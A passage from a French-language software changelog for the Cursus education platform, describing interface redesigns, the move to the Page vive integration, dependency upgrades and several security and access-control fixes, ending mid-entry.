# Changelog

## v2.365.0 (2026-12-10)

### Messages : plus clair, moins de décor

- **Au survol d'un message**, la barre d'actions retrouve des boutons de
  taille normale (ils étaient réduits à 18 px, difficiles à viser).
- **Réactions :** des pastilles plates, sans ombre ni rebond. Le bouton
  « ajouter une réaction » n'apparaît plus qu'au survol du message.
- **Message épinglé :** le mot « Épinglé » à côté de l'heure remplace la
  ligne teintée. Le bandeau des épinglés devient neutre et annonce
  « 2 épinglés » au lieu d'une pastille orange.
- **Code :** le code dans une phrase garde la couleur du texte (il était
  orange et encadré) ; un bloc de code n'a plus de cadre dans le cadre.
- **Zone de saisie :**
  - au repos, il reste « Aa » (mise en forme), « @ », emoji, pièce jointe
    et Envoyer ; les boutons de mise en forme se déplient avec « Aa » et
    l'application s'en souvient ;
  - le rappel « Maj+Entrée pour aller à la ligne » et la programmation
    d'envoi n'apparaissent que lorsqu'on écrit ;
  - plus de halo autour du champ quand on écrit.
- **En-tête du canal :** une icône par action (les filtres de recherche et
  les devoirs du canal avaient le même calendrier) ; « Messages
  programmés » n'apparaît que s'il y en a. En conversation privée, l'avatar
  de la personne remplace l'icône générique.
- **Fil :**
  - le haut de l'historique dit « Début de #canal » ou « Début de votre
    conversation avec … » au lieu d'un simple trait ;
  - la date collée en haut ne barre plus le message qui passe dessous ;
  - les messages ne rejouent plus d'animation à chaque ouverture de canal.
- **Vos propres messages** montrent vos initiales, comme les autres les
  voient, et non le logo.
- **Listes :**
  - dans la barre latérale, les petits avatars affichent une lettre
    lisible au lieu de deux illisibles ;
  - sur téléphone, les canaux perdent leur pastille colorée, et
    « Étudiant » ne s'affiche plus sous chaque nom.
- **Étudiants :** le bouton « ? » ne recouvre plus « Envoyer » ; il est
  masqué dans une conversation ouverte et reste disponible ailleurs.

## v2.364.0 (2026-12-10)

### Page vive : la version prof dans l'application

- Dans l'application, l'onglet Page vive ouvre l'espace de la promo en prof
  pour l'équipe : édition, tableau, point de la semaine. Il suffit de se
  connecter une fois à Page vive dans le panneau ; la session y reste et
  s'efface quand vous vous déconnectez de Cursus.
- Sans compte Page vive (un intervenant, par exemple), « Voir comme un
  élève » montre l'espace tel que le voient les étudiants.
- Sur le web, le navigateur ne laisse pas Page vive vous reconnaître dans
  Cursus : le bouton « Version prof » ouvre l'espace dans un nouvel onglet.

## v2.363.3 (2026-12-10)

### Site cursus.school : Page vive à la place de Live et des cours

- La page d'accueil ne présente plus Live ni la liseuse de cours, retirés de
  Cursus. Elle présente les quiz en direct lancés dans Page vive et joués dans
  Cursus, l'espace de la promo et le suivi de promo (des chiffres de promo,
  rien d'individuel).
- Les cas d'usage, le comparatif, la FAQ et la feuille de route suivent ; une
  question « C'est quoi Page vive ? » explique le partage entre les deux.
- Sur téléphone, la démo du quiz ne dépasse plus de l'écran.

## v2.363.2 (2026-12-10)

### Ménage après le passage à Page vive

- Le centre de notifications perd son filtre « Live », et les réglages leurs
  raccourcis Live et Pulse ainsi que la mention des invitations Live : ces
  modules n'existent plus.
- La démo parle des quiz Page vive au lieu des quiz Spark et de l'onglet Live.
- **Sécurité :** la politique de contenu (CSP) n'autorise plus le code évalué
  à la volée (`unsafe-eval`, WebAssembly) ni les scripts du CDN jsdelivr, qui
  ne servaient qu'aux notebooks Python de Lumen.
- **Documentation :** le README, les permissions et la charte décrivent Page
  vive à la place de Lumen et de Live ; `docs/LUMEN.md` est retiré.

## v2.363.1 (2026-12-10)

### Import d'étudiants : seulement dans vos promotions

- Un enseignant ne peut plus importer d'étudiants que dans une promotion
  dont il est responsable. L'administration peut toujours importer partout.
- Un import sans promotion, ou vers une promotion qui n'existe pas, est
  refusé au lieu de créer des comptes rattachés à rien.

## v2.363.0 (2026-12-10)

### Moins de décor, plus de lisibilité

- **Connexion :** une page claire avec le formulaire au centre. Le panneau
  sombre, ses cercles décoratifs et la liste d'arguments disparaissent.
- **Première connexion :**
  - la présentation passe de 5 à 3 étapes (bienvenue, photo, salons) ; la
    visite des fonctions et l'écran « C'est parti ! » sont retirés ;
  - sur téléphone, la fenêtre de confidentialité s'ouvre en plein écran et
    ses rubriques ne sont plus écrasées.
- **Devoirs (étudiant) :** l'anneau de progression et les quatre pastilles
  colorées laissent place à une phrase (« 4 rendus sur 8 devoirs · 2 à
  rendre ») et une barre fine.
- **Documents :** le type de fichier (« Fichier », « Lien », « Tableur »)
  s'affiche en entier, au lieu de « F… ».
- **Messages :** sans conversation ouverte, « Choisissez une conversation »
  remplace « Bienvenue ! », et les astuces perdent leurs encadrés.
- **États vides :** l'icône n'est plus posée dans un carré coloré.
- **Partout :**
  - plus de halo autour de l'icône active du rail ni autour des grandes
    icônes des pages de rendez-vous ;
  - plus de flou derrière les fenêtres, ni de dégradé sur les séparateurs ;
  - une seule couleur d'actif dans le rail ;
  - les fenêtres et grands panneaux s'arrondissent à 12 px.

## v2.362.1 (2026-12-10)

### Démo

- La page Rendez-vous de la démo n'est plus vide : types de rendez-vous,
  disponibilités, rendez-vous de la semaine et campagne de soutenances.
- Messages s'ouvre directement sur #general au lieu d'un écran vide.

### Rendez-vous

- Dans le calendrier, le nom de l'étudiant reste lisible sur un rendez-vous
  de 30 minutes.

## v2.362.0 (2026-12-10)

### Import d'étudiants : les mots de passe temporaires s'affichent

- Un étudiant importé sans mot de passe recevait un mot de passe temporaire
  que personne ne voyait : il ne pouvait pas se connecter. Après l'import,
  la fenêtre affiche maintenant ces mots de passe une seule fois, avec
  « Copier » et « Télécharger (.csv) ».
- Fermer la fenêtre ou relancer un import sans les avoir copiés ni
  téléchargés demande confirmation.
- Le pied de la fenêtre (Fermer, Ajouter) reste visible quand la liste
  s'allonge.

### Import par fichier sur l'appli de bureau

- L'import d'un fichier CSV échouait sur l'appli de bureau. Il lit
  désormais le même format que dans le navigateur (`name;email;password`)
  et signale un en-tête manquant.

### Côté étudiant

- L'appli étudiante connaît enfin les modules coupés par l'administration :
  les Jeux, désactivés par défaut, n'apparaissent plus.
- La palette de commandes ne cherche plus dans les autres promotions, ce qui
  produisait des erreurs d'accès.

## v2.361.0 (2026-12-09)

### Plus de liseré coloré

- Les barres de couleur sur le bord gauche des cartes, lignes et encadrés
  disparaissent partout : événements de l'agenda, messages épinglés,
  citations, aperçus de lien, cartes devoirs, réservation, signets,
  notifications, administration.
- L'état passe par un mot, un badge ou le fond : l'épingle pour un message
  épinglé, le fond pour l'élément sélectionné, un badge « À vérifier » pour
  un rendu d'examen à risque.
- « Prochaines échéances » : les en-têtes de type passent en gris, et une
  échéance lointaine s'affiche en badge neutre plutôt qu'en vert.

### Sur téléphone

- L'agenda s'ouvre en vue Jour et « Mes rendez-vous » en liste.
- En-tête Rendez-vous compact, onglets sur une seule ligne qui défile.
- Le bouton « ? » n'est plus caché sous la barre du bas.
- Onglets, sélecteur de promo et liens des cartes offrent une zone de
  toucher de 44 px.

## v2.360.0 (2026-12-09)

### Accueil étudiant : « Les 7 prochains jours »

- **Une liste par jour** (Aujourd'hui, Demain, Vendredi 11 décembre…) avec,
  sur chaque ligne, ce qui est attendu : « Rendre », « Rendu », ou l'examen en
  salle avec l'heure et la salle. Les rendus en retard apparaissent en tête.
- Sous la salutation, une phrase résume la semaine : « 2 devoirs à rendre
  cette semaine. »
- La dernière note et les messages non lus tiennent sur une ligne chacun.
- Le bandeau « Bienvenue sur Cursus », les cartes d'accueil et le tableau de
  widgets personnalisable disparaissent.

### Survol

- Les cartes cliquables ne décollent plus au survol : seule la bordure fonce.
  Les halos colorés des disponibilités et du jour choisi dans la prise de
  rendez-vous disparaissent aussi.

## v2.359.0 (2026-12-09)

### Accueil enseignant : « À faire » d'abord

- **Trois chiffres** en haut : rendus à corriger, taux de rendu des devoirs
  échus (hors examens en salle) et prochaine échéance.
- **À faire** : ce qui vous attend, du plus urgent au moins urgent, avec une
  action par ligne : corriger les rendus sans note, publier un brouillon qui
  tombe dans la semaine, suivre un devoir où moins de la moitié des étudiants
  ont rendu à 3 jours de l'échéance, préparer un CCTL ou une soutenance.
- À côté, l'agenda du jour et les messages non lus ; dessous, les échéances
  des 14 prochains jours et les derniers rendus.
- **Promo** : le sélecteur de l'en-tête propose « Toutes les promos » sur
  cet onglet ; « Nouveau devoir » est juste à côté.
- **Onglets** : À faire, Suivi (Étudiants ou Engagement), Analyse, et un
  menu Plus pour Promotions, Page vive et Admin. Sur téléphone, la rangée
  défile au lieu de passer à la ligne.
- **Frise** : elle passe dans Devoirs, en vue « Liste | Frise ».

### Correctifs

- **Fenêtre d'un devoir** : « Complet » et 100 % s'affichaient dès le premier
  rendu ; le total est maintenant le nombre d'étudiants attendus.
- **Rendez-vous** : l'état de Microsoft et de l'envoi d'e-mails, perdu avec la
  barre latérale, revient dans l'en-tête de la page.
- **Démo** : « Corriger » ouvre bien la fenêtre du devoir avec ses rendus.

## v2.358.1 (2026-12-09)

### Correctifs relevés par l'audit d'interface

- **Échéances** : le widget de l'accueil étudiant affichait « à l'instant »
  pour toute échéance future ; il indique maintenant « Dans 2 jours ».
- **Compte à rebours** : il visait minuit UTC au lieu de l'heure réelle de
  l'échéance, soit plusieurs heures d'écart.
- **Dates du calendrier** : un clic sur une case de l'agenda, le glisser-
  déposer, le statut « en retard », l'objectif du jour ou un nom de fichier
  exporté prenaient parfois la veille, faute de calculer le jour en heure
  locale.
- **Démo** : l'onglet Engagement s'affiche avec ses noms, rendus et un
  étudiant à risque ; le hub Jeux ne lève plus trois messages d'erreur, et un
  message identique n'est plus empilé.
- **Connexion** : « Créer un compte étudiant » n'apparaît que si l'inscription
  est ouverte. Pendant la bêta, un court message invite à demander ses
  identifiants. Même règle pour les boutons de création de compte de la démo.
- **Accent personnalisé** : appliqué dès le démarrage, et aux boutons d'action
  (Envoyer, Créer, Enregistrer) qui gardaient le bleu du thème.
- **Raccourci** : Ctrl+, (Cmd+, sur macOS) ouvre les réglages.
- **Fiche projet étudiant** : ses styles ne débordent plus sur le reste de
  l'application (un orange #F39C12 remplaçait celui des échéances).
- **Chiffres** : scores, compteurs et anneaux de progression passent en
  chiffres tabulaires au lieu de la police à chasse fixe.

## v2.358.0 (2026-12-09)

### Refonte visuelle, étape 3 : une navigation plus courte

- **La barre latérale ne s'ouvre que là où elle porte une liste** : Messages
  (les salons), Documents (les dossiers) et Fichiers (les étudiants). Accueil,
  Devoirs, Agenda, Rendez-vous et Jeux rendent ces 240 px au contenu.
- **Devoirs** : le choix de la promotion, « Nouveau projet » et « Modifier le
  projet » passent dans l'en-tête de la page. Sur mobile, l'en-tête se réduit
  au titre, au sélecteur de promo et à un bouton « + ».
- **Rendez-vous** : « Copier mon lien », l'adresse publique à coller en
  signature, rejoint l'en-tête de la page.
- **Un seul nom par destination**, identique sur ordinateur et sur mobile :
  « Agenda » (au lieu de « Calendrier ») et « Rendez-vous » (au lieu de
  « RDV »).
- **Étudiants** : Agenda et Documents apparaissent dans le rail, démo
  comprise. Les documents de la promo se consultent en lecture.
- Le sélecteur Accueil / Frise de la barre latérale disparaît : il ne suivait
  pas les onglets du tableau de bord et menait l'étudiant à une page vide.

## v2.357.0 (2026-12-09)

### Refonte visuelle, étape 2 : quatre règles appliquées partout

- **Types de devoir en gris** : Livrable, CCTL, Soutenance, Étude de cas et
  Mémoire s'affichent dans une même étiquette neutre. La couleur ne dit plus
  que l'état : orange pour moins de 72 h ou un retard, vert pour rendu ou
  corrigé. La soutenance n'emprunte plus l'orange de l'urgence, ni le mémoire
  le rouge de l'erreur. Le liseré coloré des prochaines échéances disparaît.
- **Casse normale partout** : plus de petits libellés en capitales forcées
  (rail, barre latérale, sections, formulaires, tableaux). Les plus petits
  passent à 11 px. Restent en capitales les initiales, les extensions de
  fichier et les jeux.
- **Survol** : une carte survolée fonce sa bordure au lieu de se soulever
  avec une ombre ; 57 effets « la carte décolle » retirés.
- **Démo** : la visite guidée en bulles est supprimée ; la liste à cocher du
  bandeau suffit, et elle ne s'ouvre plus d'elle-même par-dessus l'écran (ni à
  l'arrivée ni à la fin du tour). Son compteur restait bloqué à 0 : il coche
  désormais la page affichée dès l'arrivée. L'étape « Prendre un rendez-vous », réservée aux
  enseignants, devient « Consulter l'agenda ».
- **Chiffres** : plus de police à chasse fixe pour les nombres ; des chiffres
  tabulaires à la place.
- Correctif : l'en-tête « Messages directs » de la barre latérale était centré.

## v2.356.0 (2026-12-09)

### Refonte visuelle, étape 1 : la palette « Clair studieux »

- **Thème clair par défaut** pour les nouveaux utilisateurs, et pour ceux
  qui n'ont jamais ouvert les réglages (ils passent du sombre au clair à la
  mise à jour). Quiconque a déjà ouvert les réglages garde son thème.
- **Nouvelle palette claire** : fond gris bleuté, cartes blanches cernées
  d'une bordure, un seul bleu pour agir (#1D5FD1), l'orange pour l'urgence,
  le vert pour ce qui est validé. Contrastes AA vérifiés.
- **Plus d'indigo ni de violet** : le bleu-violet disparaît de tous les
  thèmes, des pages de rendez-vous, des e-mails et de l'administration. Les
  dégradés, halos et icônes « étincelles » s'en vont aussi, et les boutons
  principaux ne se soulèvent plus au survol.
- **Typographie** : Inter pour le texte, Manrope pour les titres (tous les
  thèmes).
- **Rayons resserrés** 6 · 8 · 12 (« arrondi » et « net » restent proposés
  dans les réglages).
- Correctifs : la migration de thème v2.272 faisait passer en sépia tout
  nouvel utilisateur à sa première ouverture des réglages ; le thème clair
  héritait de quelques ombres et fonds du thème sombre.

## v2.355.5 (2026-12-09)

### Une interface en français soigné

- **Vouvoiement** : l'application et la démo vouvoient désormais ; le
  tutoiement subsistait par endroits. Les e-mails restent à relire.
- **Accents et typographie** : « Étudiant », « Échéances », « Général »… et
  une espace avant les deux-points.
- **Réglages** : la version affichée est la vraie (lue dans le paquet), et les
  informations inventées disparaissent (« Dernière mise à jour : mars 2026 »,
  liste d'intervenants factice, « Connecté depuis »).
- **Publication programmée** : l'échéance s'écrit « mercredi 16 décembre à
  23 h 59 » au lieu d'une date ISO.
- **Page Devoirs** : la carte projet compte les mêmes rendus que l'en-tête
  (39/80, plus 39/120) et les types s'accordent au pluriel (« 4 Livrables »).
- **Démo** : textes relus, rappel du Projet Web cohérent avec le message épinglé.

## v2.355.4 (2026-12-09)

### Rendez-vous : le bon jour

- **Calendrier des rendez-vous** : un clic sur un créneau envoyait la date de
  la veille à la fenêtre de création (lundi devenait dimanche), et « aujourd'hui »
  était surligné un jour trop tard. La date était calculée en UTC à partir d'un
  minuit local ; elle l'est désormais en heure locale.

## v2.355.2 (2026-12-09)

### Tableaux de bord : des chiffres qui se recoupent

- **Etudiant** : les widgets Echeances, compte a rebours et calendrier
  comptent enfin les examens. L'onglet CCTL restait toujours vide, et
  quelques retards suffisaient a chasser les echeances a venir.
- **Enseignant** : les CCTL et soutenances n'entrent plus dans les taux de
  rendu (plus de « 0 % de rendus » sur un examen). « X rendus a evaluer » ne
  compte que les rendus sans note : un devoir deja corrige annoncait encore
  ses 17 copies.
- **Carte multi-promo** : « 4/20 rendus » au lieu d'un « 4/20 » qui se lisait
  comme une note, « corriges » au lieu de « notes ».
- **Agenda** : le debut d'un devoir s'intitule « Debut : ... » au lieu de
  ressembler a une seconde echeance ; plus de « 01h00 » sur les evenements
  d'une journee entiere ; le resume de la semaine ignore les examens.
- **Demo** : memes chiffres partout (« 22 a noter » a cote de « 0 a noter »
  auparavant), une promo par carte, des heures de rendu realistes.

## v2.355.1 (2026-12-09)

### Securite : pdfjs-dist 5.7 -> 6.5

- Fin de la derniere alerte haute qui touchait le code de l'application
  (GHSA-hq66-cqwq-w95j). Risque reel faible pour Cursus : la faille vise la
  visionneuse PDF.js avec `enableScripting`, que Cursus n'utilise pas (rendu
  maison par `getDocument` et `render`), et la CSP bloque les scripts injectes.
- pdf.js 6 retire `PDFDocumentProxy.destroy()` : le visualiseur libere
  desormais le document par sa tache de chargement, ce qui annule aussi un
  chargement en cours quand on change de document (il fuyait jusqu'ici).
- Verifie dans Chromium sur le vrai composant, en build de production :
  rendu de 2 pages, recherche (`page 2` : 1/1), changement de document en
  plein chargement, demontage sans erreur.

npm audit : 17 alertes -> 16, une seule haute : `tar`, utilise uniquement par
electron-builder pour construire les installeurs.

## v2.355.0 (2026-12-09)

### Application de bureau : Electron 38 -> 45

- **Electron 45** (derniere version stable) : fin des deux alertes de
  securite hautes d'Electron 38 et de son `extract-zip`.
- **better-sqlite3 13** : le module repose desormais sur N-API et livre un
  binaire precompile par plateforme, valable sous Node comme sous Electron.
  Plus de recompilation apres chaque mise a jour d'Electron, plus de
  toolchain C++ a installer (postes de dev, CI, image Docker).
  `electron-rebuild` et le script `npm run rebuild` disparaissent.
- **Paquetage** : seul le binaire de la plateforme visee est embarque, sans
  les sources SQLite (~10 Mo). better-sqlite3 pese 2,3 Mo dans l'application.
- **Dialogues de fichiers** : depuis Electron 43 ils s'ouvraient toujours dans
  Telechargements ; le dernier dossier utilise est de nouveau retenu.
- **Notifications macOS** : Electron exige maintenant une application signee
  pour les afficher. L'application macOS ne l'etant pas, le rappel de rendu
  s'affiche alors dans la fenetre, au prochain passage au premier plan si elle
  est cachee (le bandeau de mise a jour reste lui aussi visible).
- `postinstall` telecharge le binaire Electron (Electron 42+ ne le fait plus a
  l'installation, or `npm run dev` en a besoin).
- `check-runtime-deps` (jobs de release) charge reellement better-sqlite3 au
  lieu de chercher un dossier de compilation qui n'existe plus.

npm audit : 19 alertes -> 17 (2 hautes : pdfjs-dist, et `tar` des outils de
build).

## v2.354.1 (2026-12-09)

### Rapidite de l'application

Mesure de depart (Lighthouse, page de connexion) : 474 Ko, affichage en
~2 s, score 97 sur mobile et 77 sur ordinateur.

- **Page de connexion** : elle telechargeait deja le tableau de bord
  (~76 Ko), parce que `/` redirige vers `/dashboard` et que le routeur charge
  la vue cible meme quand l'ecran de connexion la remplace. Sans session, la
  navigation est mise en attente puis reprise apres la connexion, lien
  profond compris (`resumeAfterLogin`, tests dans `tests/frontend/router`).
- **Apercu des tableurs** : read-excel-file (20 Ko compresses) remplace
  exceljs (264 Ko, et une faille sans correctif dans sa dependance unzipper).
  Les dates s'affichent au format francais au lieu de la chaine JavaScript
  brute. Teste sur un vrai .xlsx (`utils/xlsxPreview.ts`).
- **Cache** : les fichiers de Vite (`/assets/`, nom hache) sont gardes un an
  au lieu de 7 jours ; les autres fichiers statiques un jour, sans
  `immutable` (un logo modifie restait bloque 7 jours). Un seul en-tete
  Cache-Control au lieu de deux (`config/nginx.conf`, applique sur le VPS).

npm audit : 25 alertes -> 19 (4 hautes : Electron et son extract-zip,
pdfjs-dist, et `tar` des outils de build).

## v2.354.0 (2026-12-09)

### Securite

- **Dependances** : 76 alertes npm audit (6 critiques, 37 hautes) ramenees a
  25 (0 critique, 6 hautes). Mises a jour compatibles (express, socket.io,
  multer, dompurify, zod, vue, vite, electron-builder, electron-updater...),
  puis nodemailer 10, @azure/msal-node 7, vitest 5, et `ws` force en 8.23
  sous socket.io-client. Restent : Electron 38 (passage a 45 a faire a part,
  avec un test de l'application de bureau), pdfjs-dist 6, exceljs (aucun
  correctif publie) et `tar` des outils de build.
- **Alertes CodeQL** : mots de passe temporaires tires sans biais
  (`crypto.randomInt`, generateur unique et teste), `search` en tableau
  ignore dans la liste admin (test), echappement HTML dans les demos de la
  page d'accueil, antislash echappe dans les tableaux markdown, UID .ics par
  randomUUID, ETag en sha256. Deux faux positifs ecartes avec justification.
- Detection des secrets et blocage des pushs qui en contiennent actives sur
  le depot.

### Image serveur : 705 Mo -> 366 Mo

Les bibliotheques de l'interface passent en devDependencies : Vite les
embarque deja, l'image serveur n'a plus a les installer. (Taille mesuree par
Docker sur le VPS ; podman annoncait 258 Mo en local.) L'application de
bureau s'allege d'autant (app.asar : 41 Mo).

### Application de bureau publiee une fois par semaine

Le serveur reste deploye a chaque fusion. L'application de bureau sort le
lundi (`release-weekly.yml`), si la CI du commit est passee, avec en notes
toutes les entrees du CHANGELOG depuis la release precedente. Release
urgente : lancement manuel depuis l'onglet Actions.

### Tests

Vitest 5 calcule la couverture v8 sur l'AST, plus finement : a tests
identiques, les branches passent de 81 % a 47 %. Seuils recales juste sous
la nouvelle mesure (`vitest.config.ts`).

## v2.353.4 (2026-12-09)

### Deploiement : webhook fiabilise et verifie

Le 2026-12-09, un runner GitHub n'a pas pu ouvrir de connexion vers le VPS
pendant 4 min 30 (aucune requete dans nginx, alors que d'autres runners
passaient) : le job a echoue en exit 28, sans le dire, et le tag et la release
ont ete sautes. Les appels precedents au webhook avaient d'ailleurs tous
echoue en silence depuis mai.

- `scripts/trigger-deploy.sh`, commun a `test.yml` et `deploy-docker.yml` :
  attend jusqu'a 5 min que le serveur soit joignable, explique chaque echec
  (code curl), reessaie le webhook, signale un secret refuse (403), puis
  **verifie** que `/health` repond la version de `package.json` sur un
  serveur redemarre. Le tag de version n'est cree qu'apres cette
  verification. Diagnostic reseau (IP du runner, DNS) si le serveur reste
  injoignable ; l'URL et le secret ne sont jamais affiches.
- `scripts/deploy.sh` redevient la source de `/opt/cursus/deploy.sh` (les deux
  avaient diverge) : attente du controle de sante du conteneur, page
  d'accueil mise a jour, plus de nettoyage global du VPS (conteneurs
  arretes, journald, apt), qui touchait aux autres services de la machine.

### Sauvegardes internes : elles ne survivaient pas aux redeploiements

- Sans `BACKUP_DIR` (cas de la production), le backup quotidien ecrivait dans
  `/app/backups`, dans le conteneur : chaque redeploiement l'effacait. Et la
  restauration automatique au demarrage cherchait dans un autre dossier
  (`<base>/../backups`) : elle n'aurait jamais rien trouve. Un seul
  `getBackupDir()` (`server/db/connection.js`) : `backups/` a cote de la base,
  soit `/data/db/backups`, sur le volume. Tests dans `restore.test.js`.
- `scripts/restore-db.js` refait pour Docker : livre dans l'image, verifie la
  sauvegarde (`integrity_check`) avant de remplacer la base, lit les `.db.gz`
  du VPS, ne restaure plus rien sans argument (liste seulement), et n'ecrase
  jamais une copie mise de cote.

### Scripts : mise a jour et menage

- `configure-smtp.sh` : un mot de passe contenant `/`, `&` ou `\` est ecrit
  tel quel ; retrait de la migration du compose, deja faite.
- `postinstall.js` : un echec de recompilation de better-sqlite3 pour
  Electron est signale comme tel (il passait pour « Electron absent »).
- `docker-compose.prod.yml` : port 3001 lie a `127.0.0.1`, comme sur le VPS
  (docker contourne ufw).
- `setup-fedora.sh` : nvm 0.41.0.
- Retires : `build-logo-transparent.js` (sa source n'existait plus) et
  `resources/icons-app/` qu'il produisait et que rien n'utilisait,
  `seed-promo-calendars.js` (amorcage du pilote, avec un secret de repli en
  dur), la configuration PM2 et `npm run server:pm2` (la production tourne
  sous Docker).

## v2.353.3 (2026-12-09)

### Correctif : nom des pieces jointes dans les messages

- Le nom d'une piece jointe (lien `📎`) est lu comme du texte par
  `DOMParser` (`htmlToText`, `utils/html.ts`) au lieu d'etre nettoye par
  regex. Le texte d'un lien rendu par marked est deja echappe : il l'etait
  une seconde fois, et `Q&A.pdf` s'affichait `Q&amp;A.pdf`.
- Remplace la passe sur les chevrons de v2.353.2, que CodeQL ne reconnaissait
  pas : l'alerte « incomplete multi-character sanitization » visait la regex
  elle-meme, qui n'existe plus.

Tests dans `tests/frontend/utils/html.test.ts` (le double echappement echoue
sans le correctif).

## v2.353.2 (2026-12-09)

### Securite : deux alertes CodeQL dans le code touche par la refonte

Toutes deux existaient deja sur main ; CodeQL les rattache a la PR parce que
la refonte a modifie ces fichiers.

- **Recherche dans un canal** (`searchMessages`) : `req.query.q` pouvait
  arriver en tableau (`?q=a&q=b`) ou en objet (`?q[x]=1`). `slice(0, 200)`
  coupait alors le nombre d'elements et non la longueur, ce qui contournait
  la limite de 200 caracteres, ou levait une exception (500). Seule une
  chaine se cherche maintenant. Test dans `messages-fts.test.js` (il echoue
  sans le correctif).
- **Nom d'une piece jointe dans un message** (`utils/html.ts`) : apres le
  retrait des balises, les chevrons restants sont retires aussi. Pas de faille
  constatee (le nom est echappe a l'affichage, puis DOMPurify passe) : la
  passe en plus leve l'alerte « incomplete multi-character sanitization ».

## v2.353.1 (2026-12-09)

### Securite : evenements du mode examen surveille

Les routes `/api/exam-events` venues de main n'avaient pas les gardes de
l'audit du 04/12.

- **Lecture entre enseignants** : `GET /api/exam-events` et `/summary`
  passaient par `requirePromo`, qui laisse passer tout compte non etudiant.
  N'importe quel enseignant lisait les evenements d'examen (sorties de focus,
  collages bloques, eleves concernes) de n'importe quelle promo. Garde
  `requirePromoAdmin` : seuls l'enseignant responsable de la promo du travail
  et l'admin y accedent.
- **Ecriture reservee aux eleves** : un enseignant qui appelait
  `POST /api/exam-events` obtenait une erreur 500 (son id negatif cassait la
  cle etrangere `student_id`). Il recoit maintenant un 403.
- **Codes d'erreur** : la route posait `err.status`, que `wrap` ne lit pas.
  Un devoir qui n'est pas un examen renvoyait 500 (et une erreur au journal)
  au lieu de 400, un devoir inexistant 400 au lieu de 404. Elle utilise
  maintenant `AppError` et `NotFoundError`.

Tests de non-regression dans `tests/backend/routes/exam-events-routes.test.js`
(12 tests, 5 echouent sans le correctif).

## v2.353.0 (2026-12-09)

### Fusion de main : le mode examen surveille rejoint la refonte

La branche `refonte/pagevive` partait de v2.340.0 et n'avait pas le mode
examen surveille (v2.341.0, publie le 14/05/2026). Il la rejoint, sans
changement de comportement.

- **Migration renumerotee** : sur main, le mode examen etait la v95, numero
  que la refonte donne au retrait des cahiers. Il devient la v101,
  idempotente. Une base deja passee par la v95 de main garde ses colonnes et
  sa table `exam_events`, et rattrape ici le `DROP TABLE cahiers` qu'elle
  n'avait jamais execute.
- **Numeros de version** : `v2.341.0` reste la release du mode examen.
  L'entree securite du 04/12, numerotee v2.341.0 dans son commit, devient
  v2.341.1 dans ce journal.
- **CodeMirror remis** : le retrait de Live (v2.344.0) l'avait enleve, or
  `ExamSessionView` et `ExamReviewView` l'importent. Aucun conflit git ne le
  signalait, mais le typecheck et le build echouaient. Seuls les quatre
  paquets que ces vues utilisent reviennent : `@codemirror/view`, `state`,
  `commands` et `lang-python`.
- IPC Electron : `exam` est enregistre a cote des modules restants
  (`lumen` et `cahiers` restent retires).
- `vue-eslint-parser` (ajoute sur main) passe en dependance directe.

## v2.352.0 (2026-12-07)

### Page vive : apercus des liens dans les messages (etape C8 du pont)

- **Lien vers Page vive dans un message** : la carte d'apercu porte la marque
  Page vive, et l'image du chapitre (1200 x 630) garde ses proportions au
  lieu d'etre rognee en carre. Verifie sur pagevive.fr : titre, description,
  image et nom du site sont servis par chaque page.

### Correctifs

- **Images des apercus de liens** : elles ne s'affichaient jamais (le proxy
  `/api/link-preview/image` exigeait l'en-tete Authorization, qu'une
  `<img src>` ne porte pas). Le proxy accepte le jeton de fichier (`?ft=`),
  comme `/uploads`, jamais le jeton de session dans l'adresse ; le client
  signe l'adresse et attend le jeton avant d'afficher la carte.

## v2.351.0 (2026-12-07)

### Page vive : chapitres et exercices dans les devoirs (etape C7 du pont)

- **Fenetre des ressources d'un devoir** : bouton « Chercher dans Page vive ».
  La recherche (chapitres, exercices, parcours) passe par le serveur Cursus,
  qui appelle la recherche publique de Page vive sans cle ni rien sur
  l'enseignant ; resultats gardes une minute. « Rattacher » ajoute le lien au
  devoir, en categorie « Page vive ».
- **Categorie « Page vive »** : un lien vers Page vive, rien d'autre (le
  serveur refuse un autre lien ou un fichier). Le meme chapitre ne se
  rattache qu'une fois a un devoir. Dans le formulaire, la pastille n'est
  proposee que pour un lien vers Page vive, et choisie d'office.
- **Carte de devoir de l'etudiant** (et liste des devoirs d'un projet) : les
  chapitres et exercices rattaches s'affichent en liens « Sur Page vive »,
  ouverts dans le navigateur ; les adresses http(s) de la description sont
  cliquables (texte toujours echappe).
- **`GET /api/pagevive/recherche?q=`** (enseignants) et champ
  `pagevive_liens` sur les devoirs de l'etudiant.

## v2.350.0 (2026-12-07)

### Page vive : onglet de suivi de la promo (etape C6 du pont)

Code contre le contrat du brief (`GET /promos/:id/seances`,
`GET /espaces/:nom/point`), comme C3 a C5.

- **Onglet « Page vive » du tableau de bord enseignant**, a la place de
  l'ancien onglet Live : chiffres cles (reussite a la derniere seance,
  reussite moyenne, participants par seance), courbe de reussite par seance
  (reticule et infobulle au survol et au clavier, courbe interrompue sur une
  seance sans taux), tableau des 20 dernieres seances avec leurs questions a
  revoir, et dernier point de la semaine (meteo, mots les plus cites,
  questions du jour). Dessine par Cursus ; le tableau sert de vue en table
  de la courbe.
- **`GET /api/pagevive/suivi/:promoId`** (equipe de la promo) : lit les deux
  routes de Page vive avec la cle de la liaison. Les reponses sont recopiees
  champ par champ : un pseudo, une phrase d'eleve ou un champ inconnu ne
  passeraient pas, meme envoyes par erreur ; taux hors de [0, 1], nombres
  negatifs et listes trop longues sont ecartes. Une question du jour a
  phrases libres n'est pas reprise.

### Developpement

- **Version web en dev** (`npm run dev:web`) : le proxy `/api` attrapait aussi
  `/api-shim.ts`, d'ou une page blanche. Il est ancre sur `/api/`.

## v2.349.0 (2026-12-07)

### Page vive : quiz en direct dans Cursus (etape C5 du pont)

Codee contre le contrat du brief (`GET /parties`), comme C3 et C4 ; la
banniere apparaitra pour de vrai quand Page vive aura son API de lecture
(lot 2 du brief) et son mode integre pour `/jouer` (lots 3 et 5).

- **Interrogation de Page vive** toutes les 15 secondes, une requete par cle
  d'enseignant qui relie au moins une promo (`services/pagevivePartie.js`).
  Une partie lancee pour une promo Page vive vaut pour chaque promo Cursus
  reliee a celle-ci. Quand la partie d'une promo commence, change ou finit,
  `pagevive:partie` part dans la salle socket de la promo. Une panne passagere
  de Page vive garde la banniere ; une cle refusee ou une promo deliee la
  retire. Un code de partie mal forme est ecarte (il entre dans le chemin).
- **`GET /api/pagevive/partie`** : la partie en cours de sa promo (la sienne en
  base pour un etudiant, la promo demandee dont il est membre pour l'equipe),
  relue au demarrage et a chaque reconnexion du socket.
- **Banniere « Quiz en cours »** (etudiants) : Jouer ouvre la partie dans le
